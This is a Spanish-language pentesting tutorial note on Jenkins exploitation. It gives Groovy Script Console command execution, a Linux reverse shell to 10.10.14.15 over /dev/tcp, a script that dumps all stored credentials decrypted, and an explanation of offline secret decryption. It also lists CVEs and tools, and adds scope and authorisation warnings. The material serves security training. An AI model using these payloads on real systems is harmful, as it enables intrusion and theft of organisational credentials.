---
tags:
  - Web/Red-Team
  - Jenkins
  - Pentesting/Explotacion
Descripción: "Con acceso a Jenkins (credenciales débiles o sin auth), la Script Console es una victoria casi inmediata: ejecuta Groovy arbitrario en el runtime del controlador, y Jenkins…"
Fecha de actualización: 2026-12-14
Nota previa: "[[00 - Descubrimiento y enumeración de Jenkins]]"
Nota siguiente: "[[02 - Detección y evasión en Jenkins]]"
Area: "[[Common Applications.base|Common Applications]]"
---

Con acceso a Jenkins (credenciales débiles o sin auth), <mark style="background: #FFB86CA6;">la **Script Console** es una victoria casi inmediata</mark>: ejecuta Groovy arbitrario en el runtime del controlador, y Jenkins suele correr como `root`/`SYSTEM`.

# Script Console (`/script`) — RCE con Groovy

En `http://jenkins:8000/script` se ejecuta Apache Groovy (Java-compatible). Ejecutar un comando:

```groovy
def cmd = 'id'
def sout = new StringBuffer(), serr = new StringBuffer()
def proc = cmd.execute()
proc.consumeProcessOutput(sout, serr)
proc.waitForOrKill(1000)
println sout
```

Reverse shell en **Linux** (a menudo devuelve `uid=0(root)`):

```groovy
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/10.10.14.15/8443;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

En **Windows**, ejecutar comandos o un reverse shell Java:

```groovy
def cmd = "cmd.exe /c dir".execute();
println("${cmd.text}");
```

# El almacén de credenciales: cómo funciona

Este es el objetivo real, y entender su mecánica es lo que separa "tengo RCE en Jenkins" de "tengo las credenciales de toda la organización".

Jenkins cifra los secretos de forma **reversible** —tiene que poder usarlos sin intervención humana—, con tres piezas en `$JENKINS_HOME`:

| Fichero | Contenido |
| - | - |
| `secrets/master.key` | <mark style="background: #ADCCFFA6;">Una clave hexadecimal larga, en **una sola línea**</mark> |
| `secrets/hudson.util.Secret` | La clave de cifrado real, **cifrada con `master.key`** |
| `credentials.xml` | Los secretos, cifrados con `hudson.util.Secret` |

El flujo es: `master.key` descifra `hudson.util.Secret`, y `hudson.util.Secret` descifra cada valor de `credentials.xml`. <mark style="background: #FFB86CA6;">Las tres piezas viven en la misma máquina</mark>, porque si no, Jenkins no podría arrancar desatendido.

> [!important]+
> La consecuencia operativa es directa: <mark style="background: #FF5582A6;">quien lee esos tres ficheros tiene todas las credenciales en claro, sin tocar la red ni volver al servidor</mark>. El descifrado se hace en local, offline, y existen utilidades públicas para hacerlo (el `jenkins_offline_decrypt` de la comunidad, o reimplementar el algoritmo en veinte líneas de Python).
>
> Y explica por qué el límite de tres líneas de [[00 - Descubrimiento y enumeración de Jenkins|CVE-2024-23897]] no es la protección que parece: `master.key` es una línea, y `hudson.util.Secret` es binario corto. Los ficheros largos —`credentials.xml`, con un bloque XML por credencial— son los únicos que el límite protege de verdad.

Con acceso autenticado a la consola de scripts hay un atajo que evita todo el proceso: la propia API de Jenkins descifra por ti.

```groovy
com.cloudbees.plugins.credentials.SystemCredentialsProvider.getInstance()
  .getCredentials().forEach{
    println(it.id)
    println(it.properties)
  }
```

`println(it.properties)` imprime los campos del objeto de credencial ya descifrados, porque el plugin los expone como texto para poder inyectarlos en los pipelines. <mark style="background: #8000E1A6;">No hay que descifrar nada: se pide educadamente</mark>.

## Qué suele haber dentro

Ordenado por lo que más daño hace en un informe:

- **Claves SSH y tokens de despliegue** hacia servidores de producción.
- **Credenciales de nube** (claves de acceso de AWS, *service principals* de Azure, cuentas de servicio de GCP), que suelen tener permisos amplios "para que el pipeline funcione".
- **Tokens de registro de contenedores** y de repositorios de artefactos: acceso de escritura a lo que la organización despliega.
- **Tokens de GitHub/GitLab**, a menudo con permiso de escritura sobre los repositorios.
- **Credenciales de dominio**, cuando Jenkins automatiza algo contra Active Directory.

> [!danger]+
> El alcance de esto excede lo que la mayoría de los alcances de engagement contemplan. <mark style="background: #FF5582A6;">Volcar el almacén de credenciales de un Jenkins te da, potencialmente, acceso a infraestructura de terceros</mark> (una cuenta de nube, un registro, un repositorio con otros clientes). Extraerlas puede estar dentro del alcance; **usarlas** casi nunca lo está sin autorización explícita y por escrito.
>
> La práctica correcta: documentar **qué credenciales existen y a qué dan acceso** —el identificador, el tipo y el destino—, demostrar el acceso con lo mínimo imprescindible, y no pivotar más allá sin confirmar el alcance. Un informe que dice "obtuve 23 credenciales, incluidas claves de AWS con permiso de administrador" es más valioso, y mucho menos arriesgado, que uno que demuestra el pivote completo sin permiso para ello.

# Vulnerabilidades conocidas

> [!important]+ CVEs de Jenkins (version-específicas)
> - **CVE-2018-1000861 + CVE-2019-1003000** — RCE **pre-auth** encadenando dos fallos (cadena de Orange Tsai): bypass de la ACL `Overall/Read` vía *dynamic routing* de Stapler + *sandbox bypass* del Script Security → Groovy ejecuta código. Afecta a Jenkins ≤ 2.153 / LTS ≤ 2.138.1. *(Ojo: `CVE-2018-1999002` es otra cosa — un arbitrary file read en Stapler; buscar el PoC por ese número no lleva a esta cadena.)*
> - **RCE autenticada por diseño** (en **cualquier** versión, no una CVE de una build concreta): un usuario con permiso `Job/Configure` o `Job/Build` puede ejecutar comandos arbitrarios en el nodo — es la base de cómo funciona un pipeline de CI/CD (un `Pipeline` Groovy, un paso `sh`/`bat` en un *freestyle job*). Si los usuarios **anónimos** tienen esos permisos (config insegura), es RCE pre-auth de facto.

> [!info]+ Modernización
> El vector estrella actual es <mark style="background: #FF5582A6;">**CVE-2024-23897**</mark> (ver [[00 - Descubrimiento y enumeración de Jenkins|discovery]]): *arg injection* en el CLI → **lectura de ficheros arbitrarios**. Se leen los secrets de `/var/lib/jenkins/secrets/` y `credentials.xml`, se descifran offline, y de ahí a RCE (o a moverse por la red que Jenkins orquesta). La Script Console sigue siendo el camino post-auth más rápido. Herramientas: `msf exploit/multi/http/jenkins_script_console`, `nuclei -tags jenkins`, y los PoC públicos de CVE-2024-23897.

Qué queda registrado de cada uno de estos pasos —y lo que no—, en [[02 - Detección y evasión en Jenkins]]; las herramientas con su invocación real, en [[03 - Arsenal de herramientas para Jenkins]].

> [!info]+ Fuentes
> - [Jenkins — Script Console](https://www.jenkins.io/doc/book/managing/script-console/) (es una funcionalidad administrativa documentada, no un fallo) · [Using credentials](https://www.jenkins.io/doc/book/using/using-credentials/) y [Credentials plugin](https://plugins.jenkins.io/credentials/) para el almacén y su cifrado reversible.
> - [Jenkins — Security advisories](https://www.jenkins.io/security/advisories/) para el mapeo versión → CVE, y [SECURITY-3314 / CVE-2024-23897](https://www.jenkins.io/security/advisory/2024-01-24/).
> - Consultado 2026-12-14.
